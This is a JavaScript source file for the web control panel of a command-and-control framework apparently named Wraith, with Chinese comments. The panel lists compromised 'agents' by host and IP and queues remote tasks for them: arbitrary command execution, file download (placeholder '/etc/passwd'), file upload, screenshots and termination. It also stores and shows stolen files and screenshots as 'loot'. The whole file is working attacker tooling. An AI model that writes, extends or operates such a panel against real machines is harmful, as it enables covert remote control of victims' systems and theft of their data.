/* Wraith C2 Web UI — app.js (零构建原生 JS)
   对应后端 3c_server.py 的 REST API。 */
"use strict";

/* ============================ 状态 ============================ */
const state = {
  agents: {},          // id -> agent dict
  selected: null,      // 当前选中 agent id
  loot: [],            // 战利品列表
  status: null,        // /api/status
  shownResultSig: {},  // per-agent 已展示结果签名（去重）
  log: [],             // 本地操作日志 [{ts, lv, msg}]
  activeTab: "console",
};

const $ = (sel) => document.querySelector(sel);
const $$ = (sel) => Array.from(document.querySelectorAll(sel));

/* ============================ 工具 ============================ */
async function api(path, opts = {}) {
  const init = { headers: {}, ...opts };
  if (init.body && typeof init.body === "object") {
    init.headers["Content-Type"] = "application/json";
    init.body = JSON.stringify(init.body);
  }
  const r = await fetch(path, init);
  let data = null;
  const ct = r.headers.get("content-type") || "";
  if (ct.includes("application/json")) data = await r.json();
  else data = await r.text();
  if (!r.ok) throw new Error((data && data.error) || ("HTTP " + r.status));
  return data;
}

function fmtTs(epoch) {
  if (!epoch) return "?";
  const d = new Date(epoch * 1000);
  return d.toLocaleTimeString("zh-CN", { hour12: false });
}
function fmtSize(n) {
  if (n == null) return "?";
  if (n < 1024) return n + " B";
  if (n < 1024 * 1024) return (n / 1024).toFixed(1) + " KB";
  return (n / 1024 / 1024).toFixed(2) + " MB";
}
function ago(epoch) {
  if (!epoch) return "?";
  const s = Math.max(0, Math.floor(Date.now() / 1000 - epoch));
  if (s < 60) return s + "s 前";
  if (s < 3600) return Math.floor(s / 60) + "m 前";
  return Math.floor(s / 3600) + "h 前";
}
function esc(s) {
  return String(s ?? "").replace(/[&<>"']/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
}
function toast(msg, lvl = "info") {
  const el = document.createElement("div");
  el.className = "toast " + lvl;
  el.textContent = msg;
  $("#toast-stack").appendChild(el);
  setTimeout(() => el.remove(), 3200);
}
function log(lv, msg) {
  state.log.unshift({ ts: new Date().toTimeString().slice(0, 8), lv, msg });
  if (state.log.length > 400) state.log.length = 400;
  renderLog();
}

/* ============================ 渲染 ============================ */
function renderAgentList() {
  const el = $("#agent-list");
  const ids = Object.keys(state.agents);
  $("#agent-n").textContent =
    Object.values(state.agents).filter((a) => a.online).length + "/" + ids.length;
  if (!ids.length) {
    el.innerHTML = '<div class="muted" style="padding:12px;text-align:center">等待 Agent 连接…</div>';
    return;
  }
  el.innerHTML = ids.map((id) => {
    const a = state.agents[id];
    const dot = a.online ? "dot-ok" : "dot-off";
    const sel = state.selected === id ? " sel" : "";
    return `<button class="agent-item${sel}" type="button" data-aid="${esc(id)}" role="listitem">
      <div class="row"><span class="host">${esc(a.hostname)}</span>
        <span class="del" data-del="${esc(id)}" title="移除" role="button">✕</span></div>
      <div class="meta">${esc(a.ip)} · ${esc(a.os)}/${esc(a.arch)}</div>
      <div class="sub"><span class="dot ${dot}"></span> ${a.online ? "在线" : "离线"} · LP ${esc(a.lp)}s · 队列 ${esc(a.pending_tasks || 0)}</div>
    </button>`;
  }).join("");
}

function renderMeta() {
  const el = $("#agent-meta");
  const a = state.agents[state.selected];
  if (!a) { el.hidden = true; return; }
  el.hidden = false;
  el.innerHTML = `
    <span class="kv"><span class="k">ID</span><span>${esc(a.id.slice(0, 16))}…</span></span>
    <span class="kv"><span class="k">在线</span><span>${esc(a.last_seen_ts ? ago(a.last_seen_ts) : "?")}</span></span>
    <span class="kv"><span class="k">进程结果</span><span>${esc(a.results || 0)} 条</span></span>
    <span class="kv"><span class="k">备注</span><span>${esc(a.notes || "—")}</span></span>
  `;
}

function renderConsoleOutput() {
  // 由 pollResults 追加；此处仅处理空状态
}

function appendOutput(text, cls = "") {
  const el = $("#console-output");
  const hint = el.querySelector(".hint");
  if (hint) hint.remove();
  const div = document.createElement("div");
  div.className = cls;
  div.textContent = text;
  el.appendChild(div);
  el.scrollTop = el.scrollHeight;
}

function renderLoot() {
  const grid = $("#loot-grid");
  const filter = ($("#loot-filter").value || "").toLowerCase();
  const items = state.loot.filter((e) =>
    !filter || (e.name || "").toLowerCase().includes(filter) ||
    (e.hostname || "").toLowerCase().includes(filter));
  if (!items.length) {
    grid.innerHTML = '<div class="muted" style="padding:24px;grid-column:1/-1;text-align:center">暂无战利品（下载/截屏结果会出现在这里）</div>';
  } else {
    grid.innerHTML = items.map((e) => renderLootCard(e)).join("");
  }
}

function renderLootCard(e) {
  const isShot = e.kind === "screenshot";
  const thumb = isShot
    ? `<img class="thumb" loading="lazy" src="/api/loot/${esc(e.id)}" alt="截图缩略图">`
    : `<div class="thumb" style="display:flex;align-items:center;justify-content:center;font-size:28px">📄</div>`;
  return `<div class="loot-card" data-loot="${esc(e.id)}">
    ${thumb}
    <div class="name" title="${esc(e.name)}">${esc(e.name)}</div>
    <div class="meta"><span>${esc(fmtTs(e.time))}</span><span>${esc(fmtSize(e.size))}</span></div>
    <div class="actions">
      <a class="btn btn-sm btn-ghost" href="/api/loot/${esc(e.id)}" download>下载</a>
      ${isShot ? `<button class="btn btn-sm btn-ghost" data-view="${esc(e.id)}" type="button">查看</button>` : ""}
      <button class="btn btn-sm btn-ghost" data-delloot="${esc(e.id)}" type="button">删除</button>
    </div>
  </div>`;
}

function renderQueue() {
  const tb = $("#queue-body");
  if (!state.selected) { tb.innerHTML = ""; return; }
  const a = state.agents[state.selected];
  api(`/api/agents/${encodeURIComponent(state.selected)}/tasks`)
    .then((r) => {
      const pending = r.pending_tasks || [];
      if (!pending.length) {
        tb.innerHTML = '<tr><td colspan="4" class="muted">无待下发任务</td></tr>';
        return;
      }
      tb.innerHTML = pending.map((t, i) => {
        const typeName = taskTypeName(t.type);
        const content = taskContent(t);
        return `<tr><td>${esc(a.hostname)}</td><td>${esc(typeName)}</td>
          <td class="mono">${esc(content)}</td><td>#${i + 1}</td></tr>`;
      }).join("");
    }).catch(() => {});
}

const MSG = { EXEC: 0x10, SLEEP: 0x30, FILE_DL: 0x40, FILE_UL: 0x41, SCREEN: 0x50, EXIT: 0xff };
function taskTypeName(t) {
  return ({ [MSG.EXEC]: "exec", [MSG.SLEEP]: "sleep", [MSG.FILE_DL]: "download",
    [MSG.FILE_UL]: "upload", [MSG.SCREEN]: "screenshot", [MSG.EXIT]: "exit" }[t] || "0x" + t.toString(16));
}
function taskContent(t) {
  const k = t.kvs || {};
  return k.cmd || k.path || k.sec || "";
}

function renderDashboard() {
  const s = state.status || {};
  const cards = [
    { num: Object.values(state.agents).filter((a) => a.online).length, lbl: "在线 Agent" },
    { num: Object.keys(state.agents).length, lbl: "Agent 总数" },
    { num: state.loot.length, lbl: "战利品数" },
    { num: s.version || "4.0-web", lbl: "服务端版本" },
  ];
  $("#stat-cards").innerHTML = cards.map((c) =>
    `<div class="stat-card"><div class="num">${esc(c.num)}</div><div class="lbl">${esc(c.lbl)}</div></div>`).join("");
}

function renderLog() {
  const el = $("#log-panel");
  if (!el) return;
  el.innerHTML = state.log.slice(0, 300).map((e) =>
    `<div class="log-e lv-${esc(e.lv)}"><span class="ts">${esc(e.ts)}</span><span class="lv">[${esc(e.lv)}]</span><span>${esc(e.msg)}</span></div>`).join("");
}

function renderClock() {
  $("#clock").textContent = new Date().toLocaleTimeString("zh-CN", { hour12: false });
}

/* ============================ 轮询 ============================ */
async function pollAgents() {
  try {
    const data = await api("/api/agents");
    state.agents = Object.fromEntries(data.agents.map((a) => [a.id, a]));
    const prev = state.selected;
    if (prev && !state.agents[prev]) state.selected = null;
    renderAgentList();
    renderMeta();
    renderDashboard();
  } catch (e) { /* 服务端未就绪时静默 */ }
}

async function pollStatus() {
  try {
    state.status = await api("/api/status");
    const online = state.status.online || 0;
    $("#stat-online").textContent = online;
    $("#stat-agents").textContent = state.status.agents;
    $("#stat-loot").textContent = "📦 " + state.status.loot + " 战利品";
    const st = $("#conn-status");
    st.textContent = "● 在线";
    st.className = "link-status on";
    renderDashboard();
  } catch (e) {
    const st = $("#conn-status");
    st.textContent = "● 离线";
    st.className = "link-status off";
  }
}

async function pollLoot() {
  try {
    const data = await api("/api/loot");
    state.loot = data.loot || [];
    renderLoot();
    renderDashboard();
  } catch (e) {}
}

async function pollResults() {
  if (!state.selected) return;
  const id = state.selected;
  try {
    const data = await api("/api/result?id=" + encodeURIComponent(id) + "&format=json");
    const list = data.results || [];
    const sigs = list.map((x) => x.time + "|" + x.size + "|" + x.data);
    let start = 0;
    const last = state.shownResultSig[id];
    if (last) {
      const idx = sigs.lastIndexOf(last);
      if (idx >= 0) start = idx + 1;
    }
    for (let i = start; i < list.length; i++) {
      appendOutput("[" + list[i].time + "] " + list[i].data, "cmd-out");
    }
    if (list.length) state.shownResultSig[id] = sigs[list.length - 1];
    renderMeta();
  } catch (e) {}
}

function pollAll() {
  pollAgents();
  pollStatus();
  pollLoot();
  pollResults();
  renderQueue();
}

/* ============================ 交互 ============================ */
function selectAgent(id) {
  state.selected = id;
  state.shownResultSig[id] = state.shownResultSig[id] || null;
  const a = state.agents[id];
  $("#agent-crumb").textContent = a ? `${a.hostname} (${a.id.slice(0, 8)}…)` : "未选择 Agent";
  $("#console-output").innerHTML =
    '<div class="hint">已选择 ' + (a ? esc(a.hostname) : "") + '。输入命令开始交互。</div>';
  renderAgentList();
  renderMeta();
  renderQueue();
  pollResults();
}

function submitCommand(e) {
  e.preventDefault();
  if (!state.selected) return toast("请先选择 Agent", "warn");
  const cmd = $("#cmd-input").value.trim();
  if (!cmd) return;
  saveHistory(cmd);
  appendOutput("$ " + cmd, "cmd-echo");
  $("#cmd-input").value = "";
  api(`/api/agents/${encodeURIComponent(state.selected)}/tasks`,
    { method: "POST", body: { type: "exec", command: cmd } })
    .then((r) => { log("ok", "exec → " + state.agents[state.selected].hostname + ": " + cmd.slice(0, 60)); renderQueue(); })
    .catch((err) => { toast("下发失败: " + err.message, "err"); });
}

function takeScreenshot() {
  if (!state.selected) return toast("请先选择 Agent", "warn");
  api(`/api/agents/${encodeURIComponent(state.selected)}/tasks`,
    { method: "POST", body: { type: "screenshot" } })
    .then(() => { toast("截屏请求已入队", "ok"); renderQueue(); })
    .catch((err) => toast(err.message, "err"));
}

function downloadFile() {
  if (!state.selected) return toast("请先选择 Agent", "warn");
  openModal("下载文件", `
    <label class="field"><span class="field-label">远端路径</span>
      <input class="input" id="dl-path" type="text" placeholder="/etc/passwd"></label>`,
  [
    { label: "取消", cls: "btn btn-ghost", fn: closeModal },
    { label: "下发下载", cls: "btn btn-primary", fn: () => {
        const p = $("#dl-path").value.trim();
        if (!p) return toast("请输入路径", "warn");
        api(`/api/agents/${encodeURIComponent(state.selected)}/tasks`,
          { method: "POST", body: { type: "download", path: p } })
          .then(() => { closeModal(); toast("下载已入队", "ok"); renderQueue(); })
          .catch((err) => toast(err.message, "err"));
      } },
  ]);
}

function uploadFile() { $("#up-file").click(); }

function killAgent() {
  if (!state.selected) return toast("请先选择 Agent", "warn");
  const a = state.agents[state.selected];
  openModal("终止 Agent", `<p>确认向 <b>${esc(a.hostname)}</b> 下发 EXIT？</p>`, [
    { label: "取消", cls: "btn btn-ghost", fn: closeModal },
    { label: "下发 EXIT", cls: "btn btn-danger", fn: () => {
        api(`/api/agents/${encodeURIComponent(state.selected)}/tasks`,
          { method: "POST", body: { type: "exit" } })
          .then(() => { closeModal(); toast("EXIT 已入队", "ok"); renderQueue(); })
          .catch((err) => toast(err.message, "err"));
      } },
  ]);
}

function clearTasks() {
  if (!state.selected) return toast("请先选择 Agent", "warn");
  api(`/api/agents/${encodeURIComponent(state.selected)}/tasks`, { method: "DELETE" })
    .then(() => { toast("已清空任务队列", "ok"); renderQueue(); })
    .catch((err) => toast(err.message, "err"));
}

function removeAgent(id) {
  api(`/api/agents/${encodeURIComponent(id)}`, { method: "DELETE" })
    .then(() => { if (state.selected === id) state.selected = null; pollAgents(); log("warn", "移除 agent " + id.slice(0, 8)); })
    .catch((err) => toast(err.message, "err"));
}

function delLoot(id) {
  api(`/api/loot/${encodeURIComponent(id)}`, { method: "DELETE" })
    .then(() => { pollLoot(); toast("已删除", "ok"); })
    .catch((err) => toast(err.message, "err"));
}

function viewShot(id) {
  openModal("截图", `<img src="/api/loot/${encodeURIComponent(id)}" alt="截图">`, [
    { label: "关闭", cls: "btn btn-ghost", fn: closeModal },
  ]);
}

/* 模态框 */
function openModal(title, bodyHtml, buttons) {
  $("#modal-title").textContent = title;
  $("#modal-body").innerHTML = bodyHtml;
  const foot = $("#modal-foot");
  foot.innerHTML = "";
  buttons.forEach((b) => {
    const btn = document.createElement("button");
    btn.className = b.cls;
    btn.type = "button";
    btn.textContent = b.label;
    btn.addEventListener("click", b.fn);
    foot.appendChild(btn);
  });
  $("#modal-backdrop").hidden = false;
}
function closeModal() { $("#modal-backdrop").hidden = true; }

/* 命令历史 (localStorage) */
function loadHistory() {
  try { return JSON.parse(localStorage.getItem("wraith-cmd-history") || "[]"); }
  catch { return []; }
}
function saveHistory(cmd) {
  const h = [cmd, ...loadHistory().filter((x) => x !== cmd)].slice(0, 100);
  localStorage.setItem("wraith-cmd-history", JSON.stringify(h));
}
let histIdx = -1;
function historyNav(dir) {
  const h = loadHistory();
  if (!h.length) return;
  histIdx = Math.min(h.length - 1, Math.max(-1, histIdx + dir));
  $("#cmd-input").value = histIdx < 0 ? "" : h[histIdx];
}

/* ============================ Tab 切换 ============================ */
function switchTab(name) {
  state.activeTab = name;
  $$(".tab").forEach((b) => {
    const on = b.dataset.tab === name;
    b.classList.toggle("on", on);
    b.setAttribute("aria-selected", on ? "true" : "false");
  });
  $$(".panel").forEach((p) => {
    const on = p.id === "p-" + name;
    p.classList.toggle("on", on);
    p.hidden = !on;
  });
  if (name === "loot") pollLoot();
  if (name === "queue") renderQueue();
  if (name === "dashboard") renderDashboard();
}

/* ============================ 事件绑定 ============================ */
function bindEvents() {
  $("#btn-refresh").addEventListener("click", pollAll);
  $("#loot-filter").addEventListener("input", renderLoot);
  $("#btn-loot-refresh").addEventListener("click", pollLoot);
  $("#btn-screen").addEventListener("click", takeScreenshot);
  $("#btn-dl").addEventListener("click", downloadFile);
  $("#btn-up").addEventListener("click", uploadFile);
  $("#btn-kill").addEventListener("click", killAgent);
  $("#btn-clear-tasks").addEventListener("click", clearTasks);
  $("#cmd-form").addEventListener("submit", submitCommand);
  $("#modal-close").addEventListener("click", closeModal);
  $("#modal-backdrop").addEventListener("click", (e) => { if (e.target.id === "modal-backdrop") closeModal(); });
  document.addEventListener("keydown", (e) => {
    if (e.key === "Escape") closeModal();
    if (e.target && e.target.id === "cmd-input") {
      if (e.key === "ArrowUp") { e.preventDefault(); historyNav(-1); }
      if (e.key === "ArrowDown") { e.preventDefault(); historyNav(1); }
    }
  });

  // 事件委托
  $("#agent-list").addEventListener("click", (e) => {
    const del = e.target.closest("[data-del]");
    if (del) { e.stopPropagation(); removeAgent(del.dataset.del); return; }
    const item = e.target.closest("[data-aid]");
    if (item) selectAgent(item.dataset.aid);
  });
  $("#loot-grid").addEventListener("click", (e) => {
    const v = e.target.closest("[data-view]");
    if (v) { viewShot(v.dataset.view); return; }
    const d = e.target.closest("[data-delloot]");
    if (d) delLoot(d.dataset.delloot);
  });
  $("#up-file").addEventListener("change", () => {
    const f = $("#up-file").files[0];
    if (!f || !state.selected) return;
    const reader = new FileReader();
    reader.onload = () => {
      const b64 = String(reader.result).split(",")[1] || "";
      openModal("上传文件 → " + esc(f.name), `
        <label class="field"><span class="field-label">远端保存路径</span>
          <input class="input" id="up-path" type="text" value="/tmp/${esc(f.name)}"></label>
        <div class="muted">大小 ${esc(fmtSize(f.size))}（beacon 端 FILE_UL 目前按原文写入，二进制可能被 base64 化）</div>`,
      [
        { label: "取消", cls: "btn btn-ghost", fn: closeModal },
        { label: "上传", cls: "btn btn-primary", fn: () => {
            const p = $("#up-path").value.trim();
            if (!p) return toast("请输入路径", "warn");
            api(`/api/agents/${encodeURIComponent(state.selected)}/tasks`,
              { method: "POST", body: { type: "upload", path: p, data: b64 } })
              .then(() => { closeModal(); toast("上传已入队", "ok"); renderQueue(); })
              .catch((err) => toast(err.message, "err"));
          } },
      ]);
    };
    reader.readAsDataURL(f);
    $("#up-file").value = "";
  });
  $$(".tab").forEach((b) => b.addEventListener("click", () => switchTab(b.dataset.tab)));
}

/* ============================ 启动 ============================ */
function init() {
  bindEvents();
  renderClock();
  setInterval(renderClock, 1000);
  pollAll();
  setInterval(pollAll, 3000);
  log("info", "Web UI 就绪");
}
init();
